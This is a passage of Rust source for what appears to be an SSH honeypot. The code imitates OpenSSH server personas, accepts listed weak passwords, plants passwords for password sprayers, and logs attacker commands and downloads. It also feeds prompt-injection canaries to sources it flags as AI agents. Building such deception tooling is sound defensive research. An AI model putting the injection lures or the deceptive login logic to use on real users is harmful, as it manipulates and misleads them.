pub(crate) mod recording;
pub(crate) mod scp;
pub(crate) mod sftp;

use crate::config::WebServer;
use crate::events::EventLogger;
use crate::lures::injection::Injector;
use crate::persona::Persona;
use crate::services::ssh::recording::Recorder;
use crate::services::ssh::scp::ScpSession;
use crate::services::ssh::sftp::{SftpSession, Upload};
use crate::shell::{ExecutedCommand, Shell, ShellExtras};
use rand::RngExt;
use ring::hmac;
use russh::keys::HashAlg;
use russh::server::{Auth, ChannelOpenHandle, Handler, Msg, Server, Session, VerifiedPublicKey};
use russh::{Channel, ChannelId, ChannelOpenFailure};
use serde_json::{Map, Value};
use std::borrow::Cow;
use std::collections::HashMap;
use std::net::{IpAddr, SocketAddr};
use std::path::PathBuf;
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Duration;

pub(crate) fn openssh_preferred() -> russh::Preferred {
    russh::Preferred {
        kex: Cow::Borrowed(&[
            russh::kex::CURVE25519,
            russh::kex::CURVE25519_PRE_RFC_8731,
            russh::kex::ECDH_SHA2_NISTP256,
            russh::kex::ECDH_SHA2_NISTP384,
            russh::kex::ECDH_SHA2_NISTP521,
            russh::kex::DH_GEX_SHA256,
            russh::kex::DH_G16_SHA512,
            russh::kex::DH_G18_SHA512,
            russh::kex::DH_G14_SHA256,
            russh::kex::EXTENSION_SUPPORT_AS_SERVER,
            russh::kex::EXTENSION_OPENSSH_STRICT_KEX_AS_SERVER,
        ]),
        host_key_certificates: Cow::Borrowed(&[]),
        key: Cow::Borrowed(&[
            russh::keys::Algorithm::Rsa {
                hash: Some(HashAlg::Sha512),
            },
            russh::keys::Algorithm::Rsa {
                hash: Some(HashAlg::Sha256),
            },
            russh::keys::Algorithm::Ecdsa {
                curve: russh::keys::EcdsaCurve::NistP256,
            },
            russh::keys::Algorithm::Ed25519,
        ]),
        cipher: Cow::Borrowed(&[
            russh::cipher::CHACHA20_POLY1305,
            russh::cipher::AES_128_CTR,
            russh::cipher::AES_192_CTR,
            russh::cipher::AES_256_CTR,
            russh::cipher::AES_128_GCM,
            russh::cipher::AES_256_GCM,
        ]),
        mac: Cow::Borrowed(&[
            russh::mac::HMAC_SHA256_ETM,
            russh::mac::HMAC_SHA512_ETM,
            russh::mac::HMAC_SHA1_ETM,
            russh::mac::HMAC_SHA256,
            russh::mac::HMAC_SHA512,
            russh::mac::HMAC_SHA1,
        ]),
        compression: Cow::Borrowed(&[russh::compression::NONE, russh::compression::ZLIB_LEGACY]),
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum AlgorithmFamily {
    OpenSsh,
    DebianBeforeOpenSsh96,
    Rhel9,
    Rhel8,
    Arch,
    CentOs7,
    RouterOs,
}

impl AlgorithmFamily {
    fn as_str(self) -> &'static str {
        match self {
            Self::OpenSsh => "openssh-modern",
            Self::DebianBeforeOpenSsh96 => "debian-openssh-8",
            Self::Rhel9 => "rhel9-openssh-8.7",
            Self::Rhel8 => "rhel8-openssh-8.0",
            Self::Arch => "arch-openssh-10",
            Self::CentOs7 => "centos7-openssh-7.4",
            Self::RouterOs => "routeros",
        }
    }
}

fn openssh_version(persona: &Persona) -> Option<(u8, u8)> {
    let version = persona.ssh_banner.split_once("OpenSSH_")?.1;
    let (major, minor) = version.split_once('.')?;
    let minor = minor
        .chars()
        .take_while(|character| character.is_ascii_digit())
        .collect::<String>();
    Some((major.parse().ok()?, minor.parse().ok()?))
}

fn algorithm_family(persona: &Persona) -> AlgorithmFamily {
    if persona.os_id == "routeros" {
        return AlgorithmFamily::RouterOs;
    }

    match (persona.os_id.as_str(), openssh_version(persona)) {
        ("debian", Some((8, 4) | (7, 9))) => AlgorithmFamily::DebianBeforeOpenSsh96,
        ("rhel", Some((8, 7))) => AlgorithmFamily::Rhel9,
        ("rhel", Some((8, 0))) => AlgorithmFamily::Rhel8,
        ("arch", Some((10, 0))) => AlgorithmFamily::Arch,
        ("centos", Some((7, 4))) => AlgorithmFamily::CentOs7,
        _ => AlgorithmFamily::OpenSsh,
    }
}

pub(crate) fn algorithm_family_name(persona: &Persona) -> &'static str {
    algorithm_family(persona).as_str()
}

fn configured_preferred(
    kex_names: &[&str],
    key: Vec<russh::keys::Algorithm>,
    cipher_names: &[&str],
    mac_names: &[&str],
    compression_names: &[&str],
) -> russh::Preferred {
    let kex = kex_names
        .iter()
        .map(|name| match *name {
            "ext-info-s" => russh::kex::EXTENSION_SUPPORT_AS_SERVER,
            "kex-strict-s-v00@openssh.com" => russh::kex::EXTENSION_OPENSSH_STRICT_KEX_AS_SERVER,
            name => russh::kex::Name::try_from(name)
                .expect("configured SSH KEX algorithms must be supported by russh"),
        })
        .collect();
    let cipher = cipher_names
        .iter()
        .map(|name| {
            russh::cipher::Name::try_from(*name)
                .unwrap_or_else(|_| panic!("russh does not support configured SSH cipher {name}"))
        })
        .collect();
    let mac = mac_names
        .iter()
        .map(|name| {
            russh::mac::Name::try_from(*name)
                .unwrap_or_else(|_| panic!("russh does not support configured SSH MAC {name}"))
        })
        .collect();
    let compression = compression_names
        .iter()
        .map(|name| {
            russh::compression::Name::try_from(*name).unwrap_or_else(|_| {
                panic!("russh does not support configured SSH compression algorithm {name}")
            })
        })
        .collect();

    russh::Preferred {
        kex: Cow::Owned(kex),
        host_key_certificates: Cow::Borrowed(&[]),
        key: Cow::Owned(key),
        cipher: Cow::Owned(cipher),
        mac: Cow::Owned(mac),
        compression: Cow::Owned(compression),
    }
}

fn rsa_ecdsa_ed25519_keys(include_ssh_rsa: bool) -> Vec<russh::keys::Algorithm> {
    let mut keys = vec![
        russh::keys::Algorithm::Rsa {
            hash: Some(HashAlg::Sha512),
        },
        russh::keys::Algorithm::Rsa {
            hash: Some(HashAlg::Sha256),
        },
    ];
    if include_ssh_rsa {
        keys.push(russh::keys::Algorithm::Rsa { hash: None });
    }
    keys.extend([
        russh::keys::Algorithm::Ecdsa {
            curve: russh::keys::EcdsaCurve::NistP256,
        },
        russh::keys::Algorithm::Ed25519,
    ]);
    keys
}

pub(crate) fn preferred_for(persona: &Persona) -> russh::Preferred {
    const DEBIAN_LEGACY_KEX: &[&str] = &[
        "curve25519-sha256",
        "curve25519-sha256@libssh.org",
        "ecdh-sha2-nistp256",
        "ecdh-sha2-nistp384",
        "ecdh-sha2-nistp521",
        "diffie-hellman-group-exchange-sha256",
        "diffie-hellman-group16-sha512",
        "diffie-hellman-group18-sha512",
        "diffie-hellman-group14-sha256",
        "kex-strict-s-v00@openssh.com",
    ];
    const RHEL9_KEX: &[&str] = &[
        "curve25519-sha256",
        "curve25519-sha256@libssh.org",
        "ecdh-sha2-nistp256",
        "ecdh-sha2-nistp384",
        "ecdh-sha2-nistp521",
        "diffie-hellman-group-exchange-sha256",
        "diffie-hellman-group14-sha256",
        "diffie-hellman-group16-sha512",
        "diffie-hellman-group18-sha512",
        "kex-strict-s-v00@openssh.com",
    ];
    const RHEL8_KEX: &[&str] = &[
        "curve25519-sha256",
        "curve25519-sha256@libssh.org",
        "ecdh-sha2-nistp256",
        "ecdh-sha2-nistp384",
        "ecdh-sha2-nistp521",
        "diffie-hellman-group-exchange-sha256",
        "diffie-hellman-group-exchange-sha1",
        "diffie-hellman-group14-sha256",
        "diffie-hellman-group14-sha1",
        "diffie-hellman-group16-sha512",
        "diffie-hellman-group18-sha512",
        "kex-strict-s-v00@openssh.com",
    ];
    const ARCH_KEX: &[&str] = &[
        "mlkem768x25519-sha256",
        "curve25519-sha256",
        "curve25519-sha256@libssh.org",
        "ecdh-sha2-nistp256",
        "ecdh-sha2-nistp384",
        "ecdh-sha2-nistp521",
        "ext-info-s",
        "kex-strict-s-v00@openssh.com",
    ];
    const CENTOS7_KEX: &[&str] = &[
        "curve25519-sha256",
        "curve25519-sha256@libssh.org",
        "ecdh-sha2-nistp256",
        "ecdh-sha2-nistp384",
        "ecdh-sha2-nistp521",
        "diffie-hellman-group-exchange-sha256",
        "diffie-hellman-group16-sha512",
        "diffie-hellman-group18-sha512",
        "diffie-hellman-group-exchange-sha1",
        "diffie-hellman-group14-sha256",
        "diffie-hellman-group14-sha1",
    ];
    const ROUTEROS_KEX: &[&str] = &[
        "curve25519-sha256",
        "curve25519-sha256@libssh.org",
        "diffie-hellman-group-exchange-sha256",
        "diffie-hellman-group14-sha256",
        "diffie-hellman-group14-sha1",
        "diffie-hellman-group-exchange-sha1",
        "diffie-hellman-group1-sha1",
    ];
    const MODERN_CIPHERS: &[&str] = &[
        "chacha20-poly1305@openssh.com",
        "aes128-ctr",
        "aes192-ctr",
        "aes256-ctr",
        "aes128-gcm@openssh.com",
        "aes256-gcm@openssh.com",
    ];
    const MODERN_MACS: &[&str] = &[
        "hmac-sha2-256-etm@openssh.com",
        "hmac-sha2-512-etm@openssh.com",
        "hmac-sha1-etm@openssh.com",
        "hmac-sha2-256",
        "hmac-sha2-512",
        "hmac-sha1",
    ];
    const OPENSSH_COMPRESSION: &[&str] = &["none", "zlib@openssh.com"];

    match algorithm_family(persona) {
        AlgorithmFamily::OpenSsh => openssh_preferred(),
        AlgorithmFamily::DebianBeforeOpenSsh96 => configured_preferred(
            DEBIAN_LEGACY_KEX,
            rsa_ecdsa_ed25519_keys(true),
            MODERN_CIPHERS,
            MODERN_MACS,
            OPENSSH_COMPRESSION,
        ),
        AlgorithmFamily::Rhel9 => configured_preferred(
            RHEL9_KEX,
            rsa_ecdsa_ed25519_keys(false),
            &[
                "aes256-gcm@openssh.com",
                "chacha20-poly1305@openssh.com",
                "aes256-ctr",
                "aes128-gcm@openssh.com",
                "aes128-ctr",
            ],
            &[
                "hmac-sha2-256-etm@openssh.com",
                "hmac-sha1-etm@openssh.com",
                "hmac-sha2-512-etm@openssh.com",
                "hmac-sha2-256",
                "hmac-sha1",
                "hmac-sha2-512",
            ],
            OPENSSH_COMPRESSION,
        ),
        AlgorithmFamily::Rhel8 => configured_preferred(
            RHEL8_KEX,
            rsa_ecdsa_ed25519_keys(true),
            &[
                "aes256-gcm@openssh.com",
                "chacha20-poly1305@openssh.com",
                "aes256-ctr",
                "aes128-gcm@openssh.com",
                "aes128-ctr",
                "aes256-cbc",
                "aes128-cbc",
            ],
            &[
                "hmac-sha2-256-etm@openssh.com",
                "hmac-sha1-etm@openssh.com",
                "hmac-sha2-512-etm@openssh.com",
                "hmac-sha2-256",
                "hmac-sha1",
                "hmac-sha2-512",
            ],
            OPENSSH_COMPRESSION,
        ),
        AlgorithmFamily::Arch => configured_preferred(
            ARCH_KEX,
            rsa_ecdsa_ed25519_keys(false),
            &[
                "chacha20-poly1305@openssh.com",
                "aes128-gcm@openssh.com",
                "aes256-gcm@openssh.com",
                "aes128-ctr",
                "aes192-ctr",
                "aes256-ctr",
            ],
            MODERN_MACS,
            OPENSSH_COMPRESSION,
        ),
        AlgorithmFamily::CentOs7 => configured_preferred(
            CENTOS7_KEX,
            vec![
                russh::keys::Algorithm::Rsa { hash: None },
                russh::keys::Algorithm::Rsa {
                    hash: Some(HashAlg::Sha512),
                },
                russh::keys::Algorithm::Rsa {
                    hash: Some(HashAlg::Sha256),
                },
                russh::keys::Algorithm::Ecdsa {
                    curve: russh::keys::EcdsaCurve::NistP256,
                },
                russh::keys::Algorithm::Ed25519,
            ],
            &[
                "chacha20-poly1305@openssh.com",
                "aes128-ctr",
                "aes192-ctr",
                "aes256-ctr",
                "aes128-gcm@openssh.com",
                "aes256-gcm@openssh.com",
                "aes128-cbc",
                "aes192-cbc",
                "aes256-cbc",
            ],
            MODERN_MACS,
            OPENSSH_COMPRESSION,
        ),
        AlgorithmFamily::RouterOs => configured_preferred(
            ROUTEROS_KEX,
            vec![
                russh::keys::Algorithm::Rsa {
                    hash: Some(HashAlg::Sha256),
                },
                russh::keys::Algorithm::Rsa { hash: None },
                russh::keys::Algorithm::Ed25519,
            ],
            &[
                "aes128-ctr",
                "aes192-ctr",
                "aes256-ctr",
                "aes128-gcm@openssh.com",
                "aes256-gcm@openssh.com",
                "aes128-cbc",
                "aes192-cbc",
                "aes256-cbc",
            ],
            &["hmac-sha2-256", "hmac-sha1"],
            &["none"],
        ),
    }
}

pub(crate) fn configure_openssh_auth_methods(config: &mut russh::server::Config) {
    let unsupported = config
        .methods
        .iter()
        .copied()
        .filter(|method| {
            let method = String::from(method);
            method != "publickey" && method != "password"
        })
        .collect::<Vec<_>>();
    for method in unsupported {
        config.methods.remove(method);
    }

    let supported = config.methods.iter().copied().collect::<Vec<_>>();
    for method in &supported {
        config.methods.remove(*method);
    }
    for method in supported.into_iter().rev() {
        config.methods.push(method);
    }
}

fn openssh_reject() -> Auth {
    let mut config = russh::server::Config::default();
    configure_openssh_auth_methods(&mut config);
    Auth::Reject {
        proceed_with_methods: Some(config.methods),
        partial_success: false,
    }
}

static SSH_AUTH_DELAY_KEY: OnceLock<[u8; 32]> = OnceLock::new();

fn user_specific_delay(user: &str) -> Duration {
    let secret = SSH_AUTH_DELAY_KEY.get_or_init(|| {
        let mut rng = rand::rng();
        std::array::from_fn(|_| rng.random_range(0..=u8::MAX))
    });
    let key = hmac::Key::new(hmac::HMAC_SHA256, secret);
    let digest = hmac::sign(&key, user.as_bytes());
    let delay_seed = digest
        .as_ref()
        .get(..4)
        .unwrap_or_default()
        .iter()
        .fold(0u32, |value, byte| (value << 8) | u32::from(*byte));
    Duration::from_micros(5_000 + u64::from(delay_seed % 4_291))
}

async fn ssh_user_specific_rejection_delay(user: &str) {
    if cfg!(any(test, feature = "fuzzing")) {
        return;
    }
    tokio::time::sleep(user_specific_delay(user)).await;
}

async fn ssh_auth_rejection_delay(user: &str) {
    if cfg!(any(test, feature = "fuzzing")) {
        return;
    }
    let delay_ms = {
        let mut rng = rand::rng();
        rng.random_range(1_500..=2_500)
    };
    tokio::time::sleep(Duration::from_millis(delay_ms) + user_specific_delay(user)).await;
}

#[derive(Clone)]
pub struct SshServer {
    events: EventLogger,
    hostname: String,
    web_server: WebServer,
    injection: Option<Arc<Injector>>,
    recording_dir: Option<PathBuf>,
    extras: ShellExtras,
    /// The server's own configuration, for the SSH servers of internal
    /// hosts reached through a tunnel.
    config: Option<Arc<russh::server::Config>>,
    /// The internal host this server stands for, and its address.
    internal: Option<(String, IpAddr)>,
    /// Logins tried against the databases of internal hosts, by address.
    db_attempts: crate::services::mysql::Attempts,
    /// Accepted passwords for each SSH address and username, shared across sessions.
    logins: Arc<Mutex<HashMap<(IpAddr, String), String>>>,
    /// Bounded spray state for planting and recognizing one password per source.
    spray: Arc<Mutex<SprayTracker>>,
}

/// Tunnels one session may have open at once.
const MAX_TUNNELS: usize = 32;
/// How long a tunnel to a service that only has a banner stays open.
const TUNNEL_LIFETIME: Duration = Duration::from_secs(60);
/// Longest one SFTP read of a bottomless file is held back.
const MAX_SFTP_DELAY: Duration = Duration::from_secs(2);

/// Longest the output of one command or piece of input is held back.
const MAX_SHELL_DELAY: Duration = Duration::from_secs(60);

impl SshServer {
    pub fn new(
        events: EventLogger,
        hostname: String,
        web_server: WebServer,
        injection: Option<Arc<Injector>>,
        recording_dir: Option<PathBuf>,
    ) -> Self {
        Self {
            events,
            hostname,
            web_server,
            injection,
            recording_dir,
            extras: ShellExtras::default(),
            config: None,
            internal: None,
            db_attempts: Arc::default(),
            logins: Arc::new(Mutex::new(HashMap::new())),
            spray: Arc::new(Mutex::new(SprayTracker::default())),
        }
    }

    /// Gives every shell the internal network and the games.
    pub fn with_shell_extras(mut self, extras: ShellExtras) -> Self {
        self.extras = extras;
        self
    }
}

/// A shell for a new channel, with prompt-injection canaries when enabled and
/// the peer address is known.
#[allow(clippy::too_many_arguments)]
fn new_shell(
    username: Option<&str>,
    hostname: &str,
    web_server: WebServer,
    injection: Option<&Arc<Injector>>,
    peer: Option<SocketAddr>,
    local: Option<IpAddr>,
    extras: &ShellExtras,
    internal: Option<&(String, IpAddr)>,
) -> Shell {
    let mut shell = match internal {
        Some((host, address)) => {
            Shell::new_with_web_server(username.unwrap_or("ubuntu"), host.clone(), web_server)
                .on_internal_host(hostname, *address)
        }
        None => Shell::new_with_web_server(username.unwrap_or("ubuntu"), hostname, web_server),
    };
    if let Some(local) = local.filter(|_| internal.is_none()) {
        shell = shell.with_local_address(local);
    }
    if let Some(peer) = peer {
        shell = shell.with_peer_address(peer.ip());
    }
    let shell = shell.with_extras(extras.clone());
    match (injection, peer) {
        (Some(injector), Some(peer)) => shell.with_injection(injector.clone(), peer),
        _ => shell,
    }
}

pub struct SshSession {
    events: EventLogger,
    peer: String,
    hostname: String,
    web_server: WebServer,
    injection: Option<Arc<Injector>>,
    recording_dir: Option<PathBuf>,
    extras: ShellExtras,
    local_address: Option<IpAddr>,
    peer_address: Option<SocketAddr>,
    username: Option<String>,
    shells: HashMap<ChannelId, Shell>,
    sftp: HashMap<ChannelId, SftpSession>,
    scp: HashMap<ChannelId, ScpSession>,
    recordings: HashMap<ChannelId, Recorder>,
    disconnected: bool,
    /// The server this session belongs to.
    server: SshServer,
    sftp_delay: Duration,
    tunnels: Arc<tokio::sync::Semaphore>,
    /// Channels that are tunnels: what comes in on them is not for a shell.
    tunnel_channels: std::collections::HashSet<ChannelId>,
}

impl SshSession {
    fn new(
        server: &SshServer,
        peer_address: Option<SocketAddr>,
        local_address: Option<IpAddr>,
    ) -> Self {
        let peer =
            peer_address.map_or_else(|| "unknown".to_string(), |address| address.to_string());
        server.events.record("ssh_connect", &peer, None, None);
        Self {
            events: server.events.clone(),
            peer,
            hostname: server.hostname.clone(),
            web_server: server.web_server,
            injection: server.injection.clone(),
            recording_dir: server.recording_dir.clone(),
            extras: server.extras.clone(),
            local_address,
            peer_address,
            username: None,
            shells: HashMap::new(),
            sftp: HashMap::new(),
            scp: HashMap::new(),
            recordings: HashMap::new(),
            disconnected: false,
            server: server.clone(),
            sftp_delay: Duration::ZERO,
            tunnels: Arc::new(tokio::sync::Semaphore::new(MAX_TUNNELS)),
            tunnel_channels: std::collections::HashSet::new(),
        }
    }

    fn ensure_shell(&mut self, channel: ChannelId) -> &mut Shell {
        self.shells.entry(channel).or_insert_with(|| {
            new_shell(
                self.username.as_deref(),
                &self.hostname,
                self.web_server,
                self.injection.as_ref(),
                self.peer_address,
                self.local_address,
                &self.extras,
                self.server.internal.as_ref(),
            )
        })
    }

    /// Waits as long as the lines a shell just ran should seem to have
    /// taken: longer for an address that has shown itself to be an agent.
    async fn hold_shell_output(&mut self, channel: ChannelId) {
        let delay = self.ensure_shell(channel).take_delay();
        if delay.is_zero() || cfg!(any(test, feature = "fuzzing")) {
            return;
        }
        let agent = self
            .peer_address
            .is_some_and(|peer| self.events.agents().is_agent(peer.ip()));
        let delay = if agent { delay * 2 } else { delay };
        tokio::time::sleep(delay.min(MAX_SHELL_DELAY)).await;
    }

    fn log_disconnect(&mut self) {
        if !self.disconnected {
            self.events
                .record("ssh_disconnect", &self.peer, self.username.as_deref(), None);
            self.disconnected = true;
        }
    }

    fn record_executed_commands(&mut self, channel: ChannelId, mode: &str) {
        let commands = self.ensure_shell(channel).take_executed();
        let channel_name = format!("{channel:?}");
        for command in commands {
            record_executed_command(
                &self.events,
                &self.peer,
                self.username.as_deref(),
                mode,
                &channel_name,
                command,
            );
        }
    }

    async fn record_session_bytes(&mut self, channel: ChannelId, input: bool, bytes: &[u8]) {
        let Some(directory) = self.recording_dir.clone() else {
            return;
        };
        if let std::collections::hash_map::Entry::Vacant(entry) = self.recordings.entry(channel) {
            match Recorder::new(&directory).await {
                Ok(recorder) => {
                    log::info!(
                        "recording SSH session channel {channel:?} to {}",
                        recorder.path().display()
                    );
                    entry.insert(recorder);
                }
                Err(error) => {
                    log::warn!("cannot create SSH session recording: {error}");
                    return;
                }
            }
        }
        if let Some(recorder) = self.recordings.get_mut(&channel) {
            let result = if input {
                recorder.input(bytes).await
            } else {
                recorder.output(bytes).await
            };
            if let Err(error) = result {
                log::warn!("cannot append SSH session recording: {error}");
                self.recordings.remove(&channel);
            }
        }
    }
}

fn record_executed_command(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    mode: &str,
    channel: &str,
    command: ExecutedCommand,
) {
    record_service_executed_command(events, peer, username, mode, channel, "ssh", command);
}

pub(crate) fn record_service_executed_command(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    mode: &str,
    channel: &str,
    service: &str,
    command: ExecutedCommand,
) {
    let mut fields = Map::from_iter([
        ("command".to_string(), Value::String(command.line.clone())),
        ("command_mode".to_string(), Value::String(mode.to_string())),
        ("cwd".to_string(), Value::String(command.cwd.clone())),
        ("exit_status".to_string(), Value::from(command.status)),
        ("channel".to_string(), Value::String(channel.to_string())),
    ]);
    fields.extend(command.fields);
    let input = match (mode, command.pasted) {
        ("exec", _) => Some("exec"),
        (_, Some(true)) => Some("pasted"),
        (_, Some(false)) => Some("typed"),
        _ => None,
    };
    if let Some(input) = input {
        fields.insert("command_input".to_string(), Value::from(input));
    }
    // A line whose output carried a payload records it, like an
    // http_request does. Only the first is recorded on the event.
    if let Some(injected) = command.injected.first() {
        fields.extend(injected.fields());
    }
    // A run of the prompt-injection command replaces ssh_command, as
    // http_injection_triggered replaces http_request.
    let kind = match command.injection_hit {
        Some(hit) => {
            fields.extend(hit);
            "ssh_injection_triggered"
        }
        None => "ssh_command",
    };
    let kind = if service == "ssh" {
        kind.to_string()
    } else {
        kind.strip_prefix("ssh")
            .map_or_else(|| kind.to_string(), |suffix| format!("{service}{suffix}"))
    };
    events.record_with(&kind, peer, username, Some(&command.line), fields);
    for download in command.downloads {
        let fields = Map::from_iter([
            ("url".to_string(), Value::String(download.url.clone())),
            (
                "download_tool".to_string(),
                Value::String(download.tool.clone()),
            ),
            (
                "output_path".to_string(),
                download
                    .output_path
                    .clone()
                    .map_or(Value::Null, Value::String),
            ),
            (
                "user_agent".to_string(),
                Value::String(download.user_agent.clone()),
            ),
            (
                "url_host".to_string(),
                download.url_host.clone().map_or(Value::Null, Value::String),
            ),
            ("command".to_string(), Value::String(command.line.clone())),
            ("cwd".to_string(), Value::String(command.cwd.clone())),
            ("channel".to_string(), Value::String(channel.to_string())),
        ]);
        events.record_with(
            &format!("{service}_download"),
            peer,
            username,
            Some(&command.line),
            fields,
        );
        crate::capture::submit(
            events,
            download,
            crate::capture::EventContext {
                service,
                peer,
                username,
                command: &command.line,
                cwd: &command.cwd,
                channel,
            },
        );
    }
    for attempt in command.exec_attempts {
        let fields = Map::from_iter([
            ("path".to_string(), Value::String(attempt.path)),
            (
                "args".to_string(),
                Value::Array(attempt.args.into_iter().map(Value::String).collect()),
            ),
            (
                "download_url".to_string(),
                attempt.download_url.map_or(Value::Null, Value::String),
            ),
            ("command".to_string(), Value::String(command.line.clone())),
            ("cwd".to_string(), Value::String(command.cwd.clone())),
            ("channel".to_string(), Value::String(channel.to_string())),
        ]);
        events.record_with(
            &format!("{service}_exec_attempt"),
            peer,
            username,
            Some(&command.line),
            fields,
        );
    }
}

fn record_uploads(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    channel: &str,
    uploads: Vec<Upload>,
) {
    for upload in uploads {
        let detail = upload.path.clone();
        let path = upload.path;
        events.record_with(
            "ssh_upload",
            peer,
            username,
            Some(&detail),
            Map::from_iter([
                ("path".into(), Value::String(path)),
                ("size_bytes".into(), Value::from(upload.size_bytes)),
                ("sha256".into(), Value::String(upload.sha256)),
                ("method".into(), Value::String(upload.method.into())),
                ("channel".into(), Value::String(channel.into())),
            ]),
        );
    }
}

struct PortForwardEvent<'a> {
    target_host: &'a str,
    target_port: u32,
    originator_address: &'a str,
    originator_port: u32,
    channel: &'a str,
    /// The internal host the target is, if it is one, and whether the port
    /// is open there.
    internal: Option<(&'a str, bool)>,
}

fn record_port_forward(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    forward: PortForwardEvent<'_>,
) {
    events.record_with(
        "ssh_port_forward",
        peer,
        username,
        Some(&format!("{}:{}", forward.target_host, forward.target_port)),
        Map::from_iter([
            (
                "target_host".into(),
                Value::String(forward.target_host.into()),
            ),
            ("target_port".into(), Value::from(forward.target_port)),
            (
                "originator_address".into(),
                Value::String(forward.originator_address.into()),
            ),
            (
                "originator_port".into(),
                Value::from(forward.originator_port),
            ),
            ("channel".into(), Value::String(forward.channel.into())),
        ])
        .into_iter()
        .chain(forward.internal.into_iter().flat_map(|(host, open)| {
            [
                ("pivot_target".to_string(), Value::from(host)),
                ("pivot_reached".to_string(), Value::Bool(open)),
                ("forward_open".to_string(), Value::Bool(open)),
            ]
        }))
        .collect(),
    );
}

pub(crate) fn weak_passwords() -> &'static [&'static str] {
    &[
        "root",
        "password",
        "123456",
        "ubuntu",
        "admin",
        "toor",
        "qwerty",
        "123456789",
    ]
}

pub(crate) fn password_accepted(password: &str, attempts: usize) -> bool {
    weak_passwords().contains(&password) || attempts >= 3
}

const MAX_SSH_LOGIN_PASSWORDS: usize = 100_000;
const SPRAY_THRESHOLD: usize = 5;

#[derive(Default)]
struct SprayTracker {
    attempts: HashMap<IpAddr, usize>,
    planted_by_peer: HashMap<IpAddr, String>,
    issued_passwords: HashMap<String, IpAddr>,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
struct PasswordDecision {
    accepted: bool,
    planted_password: bool,
    planted_reuse: bool,
    planted_for: Option<IpAddr>,
}

fn ssh_password_accepted(
    tracker: &Mutex<SprayTracker>,
    logins: &Mutex<HashMap<(IpAddr, String), String>>,
    ip: IpAddr,
    user: &str,
    password: &str,
) -> PasswordDecision {
    let Ok(mut tracker) = tracker.lock() else {
        return PasswordDecision::default();
    };
    if tracker.attempts.len() >= MAX_SSH_LOGIN_PASSWORDS && !tracker.attempts.contains_key(&ip) {
        tracker.attempts.clear();
        tracker.planted_by_peer.clear();
        tracker.issued_passwords.clear();
    }
    let attempts = tracker.attempts.entry(ip).or_default();
    *attempts = attempts.saturating_add(1);
    let attempts = *attempts;

    let Ok(mut logins) = logins.lock() else {
        return PasswordDecision::default();
    };
    let key = (ip, user.to_string());
    if let Some(accepted_password) = logins.get(&key) {
        return PasswordDecision {
            accepted: accepted_password == password,
            ..PasswordDecision::default()
        };
    }

    if weak_passwords().contains(&password) {
        if attempts >= SPRAY_THRESHOLD {
            return PasswordDecision::default();
        }
        if logins.len() >= MAX_SSH_LOGIN_PASSWORDS {
            logins.clear();
        }
        logins.insert(key, password.to_string());
        return PasswordDecision {
            accepted: true,
            ..PasswordDecision::default()
        };
    }

    if let Some(issued_for) = tracker.issued_passwords.get(password).copied() {
        return PasswordDecision {
            accepted: true,
            planted_reuse: issued_for != ip,
            planted_for: (issued_for != ip).then_some(issued_for),
            ..PasswordDecision::default()
        };
    }
    if let Some(planted_password) = tracker.planted_by_peer.get(&ip) {
        return PasswordDecision {
            accepted: planted_password == password,
            ..PasswordDecision::default()
        };
    }

    const COMMON_PASSWORDS: &[&str] = &[
        "12345678",
        "1234567890",
        "qwerty123",
        "password1",
        "admin123",
        "welcome1",
        "letmein",
        "changeme",
    ];
    let unusual = (6..=32).contains(&password.len())
        && password.bytes().all(|byte| (0x21..=0x7e).contains(&byte))
        && !COMMON_PASSWORDS.contains(&password);
    let has_pinned_login = logins.keys().any(|(source, _)| *source == ip);
    if attempts < SPRAY_THRESHOLD || has_pinned_login || !unusual {
        return PasswordDecision::default();
    }

    tracker.planted_by_peer.insert(ip, password.to_string());
    tracker.issued_passwords.insert(password.to_string(), ip);
    PasswordDecision {
        accepted: true,
        planted_password: true,
        ..PasswordDecision::default()
    }
}

/// Accepts SSH connections, applying the central policy before the
/// handshake, and runs each session (what `Server::run_on_socket` does).
pub async fn serve(
    server: &mut SshServer,
    config: Arc<russh::server::Config>,
    listener: tokio::net::TcpListener,
) -> std::io::Result<()> {
    let bound_address = listener.local_addr()?;
    server.config = Some(config.clone());
    loop {
        let (stream, peer) = listener.accept().await?;
        let Some(stream) = crate::central::admit(&server.events, "ssh", stream, peer) else {
            continue;
        };
        if config.nodelay {
            let _ = stream.set_nodelay(true);
        }
        let local = stream
            .local_addr()
            .map_or(bound_address.ip(), |address| address.ip());
        let handler = server.new_client_with_local(Some(peer), Some(local));
        let config = config.clone();
        tokio::spawn(async move {
            match russh::server::run_stream(config, stream, handler).await {
                Ok(session) => {
                    if let Err(error) = session.await {
                        log::debug!("SSH session from {peer} ended: {error}");
                    }
                }
                Err(error) => log::debug!("SSH handshake from {peer} failed: {error}"),
            }
        });
    }
}

/// What an internal host's port does with a tunnel opened to it: the SSH
/// port is another fake SSH server, the database port the fake database,
/// and the rest say what their service would and hang up.
async fn serve_tunnel(
    server: SshServer,
    network: Arc<crate::lures::pivot::Network>,
    host: crate::lures::pivot::Host,
    port: u16,
    peer: Option<SocketAddr>,
    channel: Channel<Msg>,
) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut stream = channel.into_stream();
    match (port, server.config.clone(), peer) {
        (22, Some(config), _) => {
            let mut inner = server.clone();
            inner.internal = Some((host.name.clone(), IpAddr::V4(host.address)));
            let handler = SshSession::new(&inner, peer, None);
            if let Ok(session) = russh::server::run_stream(config, stream, handler).await {
                let _ = session.await;
            }
        }
        (3306, _, Some(peer)) => {
            let trail = server.extras.trail.as_ref();
            let extras = crate::services::mysql::DbExtras {
                passwords: trail
                    .map_or_else(Vec::new, |trail| trail.db_password_candidates(&host.name)),
                live_passwords: None,
                leak_keys: None,
                handover: trail
                    .map_or_else(Vec::new, |trail| trail.handover(&host.name, Some(&network))),
                seed_name: Some(host.name.clone()),
            };
            let _ = crate::services::mysql::handle_client(
                stream,
                peer,
                server.events.clone(),
                host.name.clone(),
                3306,
                server.db_attempts.clone(),
                Arc::new(extras),
            )
            .await;
        }
        (8200, _, Some(peer))
            if host.name.starts_with("vault")
                && server
                    .extras
                    .decoys
                    .as_ref()
                    .is_some_and(|decoys| decoys.has("vault")) =>
        {
